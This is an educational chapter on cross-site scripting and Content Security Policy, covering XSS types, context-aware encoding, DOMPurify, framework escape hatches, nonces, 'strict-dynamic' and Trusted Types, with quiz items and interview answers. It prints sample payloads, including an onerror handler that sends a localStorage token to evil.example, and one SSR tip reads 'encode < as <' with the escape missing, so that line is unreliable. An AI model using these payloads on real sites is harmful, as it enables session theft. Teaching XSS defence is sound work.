title: Cross-Site Scripting and Content Security Policy

Cross-site scripting (XSS) is when an attacker gets their own JavaScript to run inside your page, where it can do anything your own code can. This chapter shows how it gets in, how to keep it out by encoding output and using safe APIs, and how a Content Security Policy stops it from running even when a bug slips through.

## Cheat sheet

| Term | What it means |
| --- | --- |
| XSS | An attacker's script runs in your page, with your site's origin and the user's session |
| Stored XSS | The script is saved on the server (a comment, a profile name) and runs for everyone who views it |
| Reflected XSS | The script comes in the request (a URL) and the server echoes it straight back into the page |
| DOM-based XSS | Your own front-end code takes data (the URL, `postMessage`) and puts it into the page unsafely |
| Source | Where untrusted data comes from: form fields, the URL, the database, another site |
| Sink | Where it ends up and could run: `innerHTML`, `eval`, `href`, `document.write`, event handlers |
| Output encoding | Turning special characters into harmless forms for the place they go: `<` becomes `&lt;` in HTML |
| `textContent` | Puts text on the page as text; never parses HTML. The safe default |
| Sanitising | Cleaning HTML you must allow (rich text) with a library such as DOMPurify |
| Auto-escaping | Templates and frameworks (React, Vue, Angular) encode values for you, unless you use an escape hatch |
| HttpOnly cookie | A cookie JavaScript cannot read: XSS cannot steal it, but can still use it |
| CSP | Content Security Policy: a response header listing which scripts the browser may run |
| Nonce | A random value in the CSP header and on each of your script tags; injected tags cannot know it |
| `'strict-dynamic'` | Scripts trusted by nonce or hash may load more scripts; host allow lists are ignored |
| Report-only | `Content-Security-Policy-Report-Only`: report what would be blocked, block nothing |
| Trusted Types | A CSP feature that makes dangerous sinks like `innerHTML` refuse plain strings |

> remember Words first: the **DOM** (Document Object Model) is the tree of elements the browser builds from HTML and that JavaScript can change. An **origin** is scheme + host + port, like `https://shop.example:443`; the browser keeps the data of each origin apart (see [cookies](#f08) and [storage](#f10)). A **payload** is the attacker's input, the text that carries the attack. To **escape** or **encode** a character is to write it in a form that the reader treats as plain text, not as code.

## What XSS is, and why it is so bad

A web page is a mix of **code** (HTML tags, JavaScript) and **data** (a user's name, a comment, a search term). XSS happens when data is put into the page in a way that the browser reads it as code.

Say a blog shows comments like this:

```js comments.js, the bug
const comment = await (await fetch("/api/comments/42")).json();
document.querySelector("#box").innerHTML = comment.text;   // the text is parsed as HTML
```

If someone posts the comment `<img src=x onerror="fetch('https://evil.example/?t='+localStorage.token)">`, every reader's browser builds an image, fails to load it, and runs the `onerror` code. That code runs **as your site**: same origin, same cookies, same storage. The browser has no way to tell it apart from your own JavaScript.

What an attacker can do once their script runs:

- **Steal tokens** kept in `localStorage` or `sessionStorage` and use them from anywhere (see [token storage](#u08)).
- **Act as the user**: send requests to your API, which carry the user's cookies automatically, to change the email, transfer money or post spam.
- **Read the page**: private messages, account numbers, CSRF tokens.
- **Change the page**: show a fake login form and capture the password, or log keystrokes.

> trap "XSS is about stealing cookies": that is one thing it can do, and HttpOnly cookies stop it. But the script does not need to steal anything to do harm: it can simply send requests from the victim's own browser while they are on your page.

### Why is XSS described as "the attacker's code runs with your origin"?
level: easy
options: It runs on the attacker's server | The browser treats it exactly like your own page's scripts, with access to your page, storage and cookies | It can only read the attacker's own data | It runs in a sandbox with no access to the page
answer: b
1. The injected script is part of your page, served from your domain.
2. The browser's same-origin rules protect origins from each other, but this script is inside your origin, so they do not apply to it.
3. It can read the DOM and storage, and every request it sends to your site carries the user's cookies.
why: The same-origin policy keeps other sites out. XSS is the attacker getting in.

## Three ways in: stored, reflected and DOM-based

The kinds of XSS differ in **where the payload comes from** and **who puts it into the page**.

| Kind | Where the payload lives | Who puts it into the page | Example |
| --- | --- | --- | --- |
| Stored | In your database | Your server or front-end, for every viewer | A comment or display name with a script in it |
| Reflected | In the request (often a link) | Your server, echoing the request | `/search?q=<script>...</script>` shown as "Results for ..." |
| DOM-based | In the URL, `postMessage` or storage | Your front-end JavaScript, in the browser | `el.innerHTML = location.hash.slice(1)` |

Stored XSS is the worst: the attacker posts once and it runs for every visitor, including admins. Step through it:

```sim flow
title=stored XSS: one comment, every reader
parties=Attacker|Server|Database|Victim
steps=Attacker>Server: POST comment <img onerror> :: The attacker posts a comment that contains an image tag with an onerror handler.|Server>Database: save the text as is :: The server stores the comment. Storing it is fine; the bug is in how it is shown later.|Victim>Server: GET /post/42 :: A reader opens the post, logged in, with a token in localStorage.|Server>>Victim: page with comment as HTML :: The comment is put into the page without encoding, so the browser parses the tag.|Victim: onerror runs steal() :: The image fails to load and the handler runs inside the victim's page, with your origin.|Victim>Attacker: token, sent to evil.example :: The script reads localStorage and sends the token away. It could also call your API as the victim.
```

Reflected XSS needs the victim to open a crafted link, so it usually travels by email or chat. **DOM-based** XSS never touches the server's HTML at all: the bug is in your own front-end code, so server-side filters cannot see it.

```js search.js, a DOM-based XSS
// https://shop.example/search#<img src=x onerror=alert(1)>
const term = decodeURIComponent(location.hash.slice(1));
document.querySelector("#title").innerHTML = "Results for " + term;   // the sink
```

> tip Think in sources and sinks: list where untrusted data comes from (forms, URL, database, other sites' messages) and where it is used (HTML, attributes, scripts, URLs). XSS is a path from a source to a dangerous sink with no encoding in between.

### A support page shows `Results for <the q parameter>`. An attacker emails users a link with a script in `q`. What kind of XSS is this?
level: easy
options: Reflected | Stored | DOM-based | Self-XSS
answer: a
1. The payload is not saved anywhere; it travels inside the link the victim clicks.
2. The server takes `q` from the request and puts it straight into the response page.
3. A payload that comes in the request and is echoed back in the response is reflected XSS.
why: Stored: saved and served to many. Reflected: echoed from the request. DOM-based: put in by front-end code.

### A single-page app reads a `?next=` parameter and runs `el.innerHTML = next`. The server never sees the value in its HTML. Which kind of XSS, and why do server filters miss it?
level: medium
options: Stored; the database hides it | Reflected; the server escapes it wrongly | DOM-based; the payload goes from the URL to the sink entirely inside the browser | It is not XSS, because the server is not involved
answer: c
1. The value is read by front-end JavaScript from `location` and written to `innerHTML`.
2. The server only sends the same static JavaScript bundle; the payload never appears in the HTML it builds.
3. That is DOM-based XSS, and only front-end fixes (a safe sink, sanitising) or CSP can stop it.
trap: If the value sits after `#`, the browser does not even send it to the server, so server logs and firewalls never see it.

## Encode output for the place it goes

The fix for XSS is not to "clean the input" once. It is to **encode the output** every time data is put into a page, in the way that fits **where** it goes. The same character is dangerous in one place and harmless in another.

| Where the data goes | What to encode | Example of a payload it stops |
| --- | --- | --- |
| HTML body: `<p>HERE</p>` | `& < > " '` to `&amp; &lt; &gt; &quot; &#39;` | `<script>...` |
| Quoted attribute: `<input value="HERE">` | the same, and always quote the attribute | `" onfocus="steal()` |
| Inside a JavaScript string | Do not; pass data as JSON in a data attribute instead | `';steal();'` |
| URL in `href` or `src` | Check the scheme is `http:` or `https:`, then URL-encode parts | `javascript:steal()` |
| CSS | Avoid putting user data in styles at all | `expression(...)`, `url(javascript:...)` |

```js encode.js, HTML encoding
function escapeHtml(s) {
  return String(s)
    .replace(/&/g, "&amp;")   // first, so the others are not double-encoded
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}
```

> trap HTML encoding is not enough for URLs: `javascript:alert(1)` has no `<`, `>` or quotes, so encoding leaves it as it is, and it still runs when clicked. For any user-given link, parse it with `new URL()` and allow only `http:` and `https:`.

```js safe-link.js
function safeHref(input) {
  try {
    const url = new URL(input, location.origin);
    return url.protocol === "https:" || url.protocol === "http:" ? url.href : "#";
  } catch {
    return "#";
  }
}
```

### A page builds `<input value="${escapeHtml(name)}">`. Is it safe against the name `" autofocus onfocus="steal()`?
level: medium
options: No, attributes need a different function | Only if the attribute is not quoted | No, because autofocus runs anyway | Yes: the quotes become `&quot;`, so the value can never close the attribute
answer: d
1. The attack needs a real `"` to close the `value` attribute and start a new one.
2. `escapeHtml` turns `"` into `&quot;`, which the browser shows as a quote character but does not treat as the end of the attribute.
3. So the whole payload stays inside `value` as text. This only holds because the attribute is quoted; in `value=${...}` with no quotes, a space alone would start a new attribute.
why: Encode for the context, and always quote attributes.

### A profile lets users add a website link, shown as `<a href="${escapeHtml(site)}">`. What can still go wrong?
level: medium
options: Nothing, the value is encoded | A `javascript:` URL has nothing to encode and runs when the link is clicked | The link breaks if it contains `&` | Browsers block every link from user data
answer: b
sim: s03-render input=link sink=innerHTML
1. `javascript:steal()` contains no `<`, `>`, `&` or quotes, so HTML encoding does not change it.
2. The browser treats a `javascript:` address in `href` as code to run on click.
3. The fix is to check the scheme: parse with `new URL()` and allow only `http:` and `https:`.

## Safe APIs: `textContent`, not `innerHTML`

In the browser you rarely need to write an encoder: pick an API that never parses HTML.

| Safe: treats the value as text | Dangerous: parses or runs the value |
| --- | --- |
| `el.textContent = s` | `el.innerHTML = s`, `el.outerHTML = s` |
| `el.setAttribute("title", s)` | `el.insertAdjacentHTML(...)`, `document.write(s)` |
| `document.createElement("b")` | `eval(s)`, `new Function(s)`, `setTimeout(s)` with a string |
| `input.value = s` | `el.setAttribute("onclick", s)`, `a.href = s` (unchecked) |

Try the same comment with each way of putting it on the page, and watch the DOM that gets built:

```sim s03-render
input=img
sink=innerHTML
```

Notice two things in the simulation. With `innerHTML`, a `<script>` tag is added but **never runs** (browsers do not run scripts inserted that way), which fools people into thinking `innerHTML` is safe. An `<img onerror>` runs at once, so it is not.

> trap "We tested with `<script>alert(1)</script>` and nothing happened, so we are safe": testing with script tags proves nothing for `innerHTML`. Real payloads use event handlers like `onerror`, `onload` or `onfocus`.

### Why does `el.innerHTML = "<script>steal()</script>"` not run `steal()`, while `el.innerHTML = '<img src=x onerror="steal()">'` does?
level: hard
options: Scripts inserted by innerHTML are never executed by design, but event handlers on elements it creates still fire | Browsers block the word "steal" | The img version only works in old browsers | Both run; the first one just runs later
answer: a
sim: s03-render input=script sink=innerHTML
1. The HTML standard says script elements created by `innerHTML` are marked as "already started", so they are never run.
2. The `img` element is created normally. It tries to load `x`, fails, and fires its `error` event, which runs the `onerror` attribute.
3. So blocking `<script>` tags, or testing only with them, leaves the real hole wide open.

## Sanitising HTML you must allow

Sometimes users really must write HTML: a rich text editor, a CMS, formatted emails. Then you cannot encode everything. You **sanitise** instead: parse the HTML, keep a short allow list of safe tags and attributes, and throw away the rest.

```js sanitise.js
import DOMPurify from "dompurify";

const dirty = '<p>Hi <b>there</b><img src=x onerror="steal()"></p>';
const clean = DOMPurify.sanitize(dirty);   // '<p>Hi <b>there</b><img src="x"></p>'
box.innerHTML = clean;

// tighter: only what a comment needs
DOMPurify.sanitize(dirty, { ALLOWED_TAGS: ["b", "i", "em", "strong", "a", "p"], ALLOWED_ATTR: ["href"] });
```

Rules for sanitising well:

- Use a maintained library (DOMPurify in the browser, or with `jsdom` on the server). Never write your own with regular expressions; HTML parsing has too many odd corners.
- Sanitise **right before** the HTML goes into the page, with the same parser the browser uses. Sanitising on input and storing the result can be undone by a later change in how it is shown.
- Keep the allow list short. Every extra tag or attribute is more to go wrong.

> trap Blocklists fail: removing `<script>` or the word `javascript` misses `<svg onload>`, `<img onerror>`, `JaVaScRiPt:`, encoded characters and many more. Allow lists of what is known to be safe are the only approach that holds.

### Your forum lets users post formatted text and you need `<b>`, `<i>` and links. What is the right approach?
level: easy
options: Strip the word `script` from every post | Encode every post with `escapeHtml` | Sanitise with an allow-list library like DOMPurify before showing it, and check link schemes | Store posts in base64
answer: c
sim: s03-render input=img sink=DOMPurify
1. Encoding everything would show `<b>` as text, so formatting would be lost.
2. Stripping words is a blocklist and is easy to get around (`<img onerror>`, mixed case).
3. A sanitiser keeps only allowed tags and attributes and drops the rest, including event handlers and `javascript:` links.

## Frameworks: auto-escaping and the escape hatches

Modern templates and frameworks **encode by default**. In React, `{comment}` is always put in as text; in Vue, `{{ comment }}` is too; Angular sanitises values bound to `innerHTML`. Server templates (Jinja2, EJS's `<%= %>`, Handlebars' `{{ }}`) encode by default as well.

So most XSS in modern apps comes through an **escape hatch**: a feature that turns encoding off.

| Framework | Safe | Escape hatch (raw HTML) |
| --- | --- | --- |
| React | `<p>{text}</p>` | `dangerouslySetInnerHTML={{ __html: text }}` |
| Vue | `{{ text }}` | `v-html="text"` |
| Angular | `{{ text }}`, `[innerHTML]` (sanitised) | `bypassSecurityTrustHtml(text)` |
| Svelte | `{text}` | `{@html text}` |
| EJS | `<%= text %>` | `<%- text %>` |
| Handlebars | `{{ text }}` | `{{{ text }}}` |

```js Comment.jsx
// safe: React encodes the text
<p>{comment.text}</p>

// only with sanitised HTML
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(comment.html) }} />

// still dangerous: frameworks do not check URLs for you
<a href={user.website}>site</a>   // validate the scheme first
```

> tip Search a codebase for its escape hatches: `dangerouslySetInnerHTML`, `v-html`, `{@html`, `bypassSecurityTrust`, `innerHTML`, `<%-`, `{{{`, `| safe`. Each hit is a place to check that the value is sanitised or fully trusted.

### A React app shows bios with `<div dangerouslySetInnerHTML={{ __html: user.bio }} />`. A user sets a bio with an `<img onerror>`. What happens?
level: easy
options: React escapes it anyway | Nothing, because React removes event handlers | The page fails to render | The handler runs for everyone who views the profile: stored XSS
answer: d
1. `dangerouslySetInnerHTML` tells React to skip encoding and set `innerHTML` directly.
2. The bio is stored in the database and shown to every visitor, so it is stored XSS.
3. Fix: sanitise with DOMPurify before passing it in, or render the bio as text.

## HttpOnly cookies: limiting the damage

If your session lives in a cookie marked **HttpOnly**, `document.cookie` cannot see it, so an XSS payload cannot copy the session and use it from the attacker's own machine.

```http
Set-Cookie: session=8f2c...; HttpOnly; Secure; SameSite=Lax; Path=/
```

That limits the damage, but does not stop the attack. The script still runs **inside the victim's browser**, and every `fetch("/api/...")` it makes carries the cookie automatically. While the victim has the page open, the attacker can do anything the user can.

| Session kept in | XSS can read it? | XSS can use it while the page is open? |
| --- | --- | --- |
| `localStorage` token | Yes: copy it and use it later, from anywhere | Yes |
| HttpOnly cookie | No | Yes, by sending requests from the page |

> remember What HttpOnly buys you: it turns "the attacker owns the account until the token expires" into "the attacker can act only while the victim's tab is open". Worth having, but the real fix is to stop XSS. See [token storage](#u08) for the full trade-off.

### Sessions are in HttpOnly cookies. An attacker finds XSS. Which can they still do?
level: medium
options: Nothing, HttpOnly blocks XSS | Read the cookie with `document.cookie` | Send requests to your API as the victim while the page is open | Use the session from their own computer next week
answer: c
1. HttpOnly hides the cookie from JavaScript, so it cannot be read or copied out.
2. But the browser still attaches it to every request the page makes, including the attacker's `fetch` calls.
3. So the attacker can act as the user from inside the page, but cannot take the session away and use it elsewhere.

## Content Security Policy

Encoding and safe APIs **prevent** XSS. A **Content Security Policy** (CSP) is a second wall: a response header that tells the browser which scripts are allowed to run. If an attacker manages to inject a script tag anyway, the browser refuses to run it.

```http
Content-Security-Policy: script-src 'nonce-r4nd0m' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```

The main sources a `script-src` can list:

| Source | Allows |
| --- | --- |
| `'self'` | Script files from your own origin |
| `https://cdn.example` | Script files from that host |
| `'nonce-abc123'` | Any script tag carrying `nonce="abc123"` |
| `'sha256-...'` | An inline script whose content has exactly that hash |
| `'strict-dynamic'` | Scripts added by an already trusted script; host lists and `'self'` are then ignored |
| `'unsafe-inline'` | Every inline script and event handler: this throws away most of the protection |
| `'unsafe-eval'` | `eval()` and `new Function()` |

With no `'unsafe-inline'`, CSP blocks **all inline code**: `<script>` blocks without a nonce or hash, `onclick=` attributes and `javascript:` links. That is exactly what most XSS payloads are. Pick a policy and see which scripts run:

```sim s03-csp
policy=self
```

> trap Allow lists of hosts are weak: `script-src 'self' cdn.jsdelivr.net` also allows every other package on that CDN, including one the attacker publishes. That is why the modern advice is a **strict CSP** with nonces or hashes and `'strict-dynamic'`, not long lists of hosts.

### A page sends `script-src 'self'`. Its own HTML has `<script>initApp()</script>` inline. What happens to that script?
level: easy
options: It runs, because it is your own code | It runs only in report-only mode | It is blocked, because `'self'` only allows script files from your origin, not inline code | It runs, but only once
answer: c
sim: s03-csp policy=self mode=enforce
1. `'self'` matches script **files** loaded from your origin.
2. Inline scripts need a nonce, a hash or `'unsafe-inline'`; this policy has none of them.
3. The browser cannot tell your inline script from an injected one, so it blocks both. Move it to a file, or add a nonce.

### A team adds `'unsafe-inline'` to their CSP to "fix" a broken page. What have they done?
level: medium
options: Let every injected inline script and event handler run again, which is how most XSS works | Nothing important; inline scripts are safe | Blocked external scripts | Turned the policy into report-only
answer: a
sim: s03-csp policy=self+unsafe-inline mode=enforce
1. Most XSS payloads are inline: `<script>...</script>`, `onerror=`, `javascript:` links.
2. `'unsafe-inline'` tells the browser to run all of them.
3. The right fix is a nonce or hash for the inline scripts you own. (If a nonce or hash is also in the policy, browsers ignore `'unsafe-inline'`, which is why it is sometimes kept only for very old browsers.)

## Nonces, hashes and strict-dynamic

A **nonce** ("number used once") is a random value the server makes **fresh for every response**. It goes in the header and on each script tag the server writes:

```js csp-nonce.js, Express
import crypto from "node:crypto";

app.use((req, res, next) => {
  res.locals.nonce = crypto.randomBytes(16).toString("base64");
  res.setHeader("Content-Security-Policy",
    `script-src 'nonce-${res.locals.nonce}' 'strict-dynamic'; object-src 'none'; base-uri 'none'`);
  next();
});
// in the template: <script nonce="<%= nonce %>" src="/app.js"></script>
```

An attacker who injects `<script>` into a comment cannot know the nonce of the response the victim will get, so their tag is blocked. A **hash** (`'sha256-...'` of the script's exact text) does the same job for inline scripts that never change, and suits static pages where you cannot add a fresh nonce.

**`'strict-dynamic'`** solves the next problem: your bundle often loads more scripts (code-split chunks, a tag manager) by creating script elements, and those have no nonce. With `'strict-dynamic'`, a script that was trusted by nonce or hash passes its trust on to scripts it adds. Browsers that understand it also ignore host lists and `'self'`, so the policy rests on nonces alone.

> trap A nonce that never changes is useless: if it is the same on every response (hard-coded, or cached in a CDN page), the attacker reads it once and puts it on their own tag.

### Your strict policy is `script-src 'nonce-X'`. Your bundle `app.js` (with the nonce) loads `chunk.js` by adding a script element, and it is blocked. What is the smallest fix?
level: hard
options: Add `'unsafe-inline'` | Add `'unsafe-eval'` | Remove the nonce from app.js | Add `'strict-dynamic'`, so scripts added by a trusted script are trusted too
answer: d
sim: s03-csp policy=nonce+strict-dynamic mode=enforce
1. With only a nonce, every script needs the nonce, and the element `app.js` creates has none.
2. `'strict-dynamic'` passes trust on: a script allowed by nonce or hash may add more scripts with `createElement` and `appendChild`.
3. Injected tags in the HTML are still blocked, because they were not added by a trusted script and have no nonce.

### A site caches its whole HTML page on a CDN for an hour, nonce included. Why is that a problem for its CSP?
level: medium
options: CDNs strip CSP headers | Every visitor gets the same nonce for an hour, so an attacker can read it and put it on an injected tag | Cached pages cannot run scripts | The hash of the page changes
answer: b
1. A nonce only works if the attacker cannot know it before the victim's page is made.
2. If the page is cached, the same nonce is served to everyone, including the attacker, who can copy it into a stored payload.
3. Fix: make the nonce per response (do not cache the HTML, or have the edge add a fresh one), or use hashes for static pages.

## Rolling out a policy, and Trusted Types

A new policy often breaks something (an analytics snippet, an inline handler someone forgot). So you start with **report-only**: the browser blocks nothing but sends a report for every violation.

```http
Content-Security-Policy-Report-Only: script-src 'nonce-r4nd0m' 'strict-dynamic'; report-to csp
Reporting-Endpoints: csp="https://example.com/csp-reports"
```

Fix what the reports show, then switch the header name to `Content-Security-Policy` to enforce it. (`report-uri` is the older way to name the endpoint and is still widely sent alongside `report-to`.)

> tip A good strict CSP to start from: `script-src 'nonce-{random}' 'strict-dynamic'; object-src 'none'; base-uri 'none'`. Add `frame-ancestors 'self'` against clickjacking (see [security headers](#s06)).

**Trusted Types** go after DOM-based XSS at its sinks. With the CSP directive `require-trusted-types-for 'script'`, the browser makes `innerHTML`, `eval` and similar sinks **refuse plain strings**. Code must pass a value made by a named policy (which, for example, runs DOMPurify), so every place that writes HTML goes through one reviewed function. Chromium browsers have supported it for years and other browsers have been adding it; check support before relying on it.

### You want to try a CSP on production without breaking anything for users. What do you send?
level: easy
options: `Content-Security-Policy` with `'unsafe-inline'` | `X-XSS-Protection: 1` | Nothing, CSP cannot be tested | `Content-Security-Policy-Report-Only` with a reporting endpoint
answer: d
sim: s03-csp policy=nonce mode=report-only
1. The report-only header makes the browser check the policy and report each violation, but block nothing.
2. You collect the reports, fix your own scripts that would break, then switch to the enforcing header.
3. `X-XSS-Protection` was an old browser filter that is now removed or ignored; send `X-XSS-Protection: 0` or nothing.

## Interview questions

### What is XSS, and what are its types? *
level: easy
**Cross-site scripting** is when an attacker gets their JavaScript to run in another user's browser, inside your site's origin. The browser cannot tell it from your own code, so it can read the page and storage, and send requests that carry the user's cookies.

| Type | Payload comes from | Put into the page by |
| --- | --- | --- |
| Stored | The database (a comment, a name) | The app, for every viewer |
| Reflected | The request (a crafted link) | The server, echoing it back |
| DOM-based | The URL, `postMessage`, storage | Front-end JavaScript, never seen by the server |

Impact: stealing tokens kept in JavaScript-readable storage, acting as the user, reading private data, showing fake login forms. Stored XSS is the most dangerous because one payload hits everyone, including admins.

### How do you prevent XSS? *
level: medium
Defence in depth, in this order:

1. **Encode output for its context**, every time: HTML body and attributes get HTML encoding (and quoted attributes), URLs get a scheme check (`http:`/`https:` only), JavaScript gets data as JSON, not as code.
2. **Use safe APIs and auto-escaping**: `textContent` instead of `innerHTML`; let React, Vue or your template engine encode. Audit every escape hatch (`dangerouslySetInnerHTML`, `v-html`, `{@html}`, `<%-`).
3. **Sanitise** HTML you must allow with an allow-list library like DOMPurify, right before it is shown.
4. **CSP**: a strict policy with nonces or hashes and `'strict-dynamic'`, so injected scripts do not run even if a bug slips through.
5. **Limit the damage**: HttpOnly, Secure, SameSite cookies for sessions, and no long-lived tokens in `localStorage`.

The point to make: input validation helps, but the core fix is at **output**, because the same data can be safe in one context and dangerous in another.

### What is the difference between encoding, escaping and sanitising?
level: medium
- **Encoding** (often called escaping) turns special characters into a form the target context reads as text: `<` becomes `&lt;` in HTML, a space becomes `%20` in a URL. The data is kept whole; it just cannot become code. You use it when the value should be plain text.
- **Sanitising** changes the data: it parses HTML and removes what is not on an allow list (scripts, event handlers, `javascript:` links). You use it when users must be able to send some HTML, as in a rich text editor.

Follow-ups an interviewer may push on:

- Encoding must match the **context**: HTML encoding does nothing against `javascript:` in an `href`.
- Sanitise with a real parser (DOMPurify), never with regular expressions, and as close to output as possible.

### Why is `innerHTML` dangerous, and what would you use instead?
level: easy
`innerHTML` parses its value as HTML, so any tags in user data become real elements, and their event handlers (`onerror`, `onload`, `onfocus`) run. A detail interviewers like: scripts inserted by `innerHTML` do not run, so testing with `<script>alert(1)</script>` wrongly "proves" it safe, while `<img src=x onerror=...>` runs at once.

Use instead:

```js
el.textContent = userText;               // text, never parsed
const b = document.createElement("b");   // build elements yourself
b.textContent = name;
el.append(b);
el.innerHTML = DOMPurify.sanitize(html); // only when HTML is truly needed
```

### React escapes everything, so is a React app safe from XSS?
level: medium
Mostly, but not fully. React encodes values in JSX text and attributes, which removes the commonest bug. The remaining holes:

- `dangerouslySetInnerHTML` with unsanitised data.
- **URLs**: `<a href={userUrl}>` with `javascript:...`. Validate the scheme yourself.
- Direct DOM work through refs (`ref.current.innerHTML = ...`) or third-party libraries that use `innerHTML`.
- Server-side rendering that puts state into a `<script>` tag with `JSON.stringify` (a `</script>` inside the data can break out; encode `<` as `<`).
- Data passed to `eval`, `new Function` or `setTimeout` with a string.

So the answer is: React makes the default safe, and you still review the escape hatches and add a CSP.

### What is Content Security Policy, and what does a good one look like? *
level: hard
CSP is a response header that tells the browser which sources of script (and other content) the page may use. Its main job against XSS is to **block inline code and unknown scripts**, so that even when an attacker injects a tag, it does not run.

A strict policy recommended today:

```http
Content-Security-Policy: script-src 'nonce-{random per response}' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'
```

- **Nonce**: a fresh random value per response, put on each of your script tags; injected tags cannot guess it. Use **hashes** for static pages.
- `'strict-dynamic'`: scripts you trust may load more scripts, so bundlers and tag loaders keep working, and host allow lists are ignored.
- `object-src 'none'` blocks plugins; `base-uri 'none'` stops an injected `<base>` tag from redirecting relative script paths.

Trade-offs to mention: host allow lists are easy to bypass (open CDNs, JSONP endpoints), `'unsafe-inline'` cancels most of the protection, nonces need server rendering and must not be cached, and you roll out with `Content-Security-Policy-Report-Only` first.

### If you already escape output, why also use CSP?
level: medium
Because escaping is a rule every developer must follow **everywhere, forever**, and one missed spot is enough. CSP is **defence in depth**: a single header that limits the damage of the bug you have not found yet.

- Escaping prevents injection; CSP stops injected code from running.
- CSP also covers third-party code you do not control and DOM-based bugs that never touch your templates.
- Its reports tell you when something is trying to run that should not, which can reveal an attack or a bug.

But CSP is not a replacement: it cannot stop HTML injection that changes the page without script (a fake form, for example), and a weak policy (`'unsafe-inline'`, wide host lists) adds little.

### Where should you store an access token in a browser app, given XSS?
level: hard
There is no place XSS cannot touch, so the question is how much damage it can do:

| Storage | XSS can steal it? | CSRF risk? |
| --- | --- | --- |
| `localStorage` / `sessionStorage` | Yes, and use it from anywhere until it expires | No, it is never sent automatically |
| JavaScript memory (a variable) | Harder, but a script on the page can still hook your code | No |
| HttpOnly, Secure, SameSite cookie | No, it cannot be read | Yes, so add SameSite and a CSRF defence |

A common strong answer: keep the session or refresh token in an **HttpOnly, Secure, SameSite** cookie (often through a backend-for-frontend), keep any access token short-lived and in memory, and put the real effort into preventing XSS with encoding and CSP. With XSS the attacker can still act as the user while the page is open, whatever you choose. See [token storage](#u08) and [CSRF](#s04).

### What are Trusted Types?
level: hard
**Trusted Types** is a browser feature, switched on through CSP, that locks down DOM XSS sinks:

```http
Content-Security-Policy: require-trusted-types-for 'script'; trusted-types app-html
```

With it, assigning a plain string to `innerHTML`, `outerHTML`, `document.write`, `eval` or a script's `src` throws an error. Code must pass a **trusted value** made by a named policy:

```js
const policy = trustedTypes.createPolicy("app-html", {
  createHTML: (s) => DOMPurify.sanitize(s),
});
el.innerHTML = policy.createHTML(userHtml);
```

The benefit is that every write of HTML goes through a few reviewed functions, so DOM-based XSS becomes hard to add by accident and easy to audit. It has been in Chromium browsers for years, with others adding support more recently, so treat it as an extra layer and check support for your users.
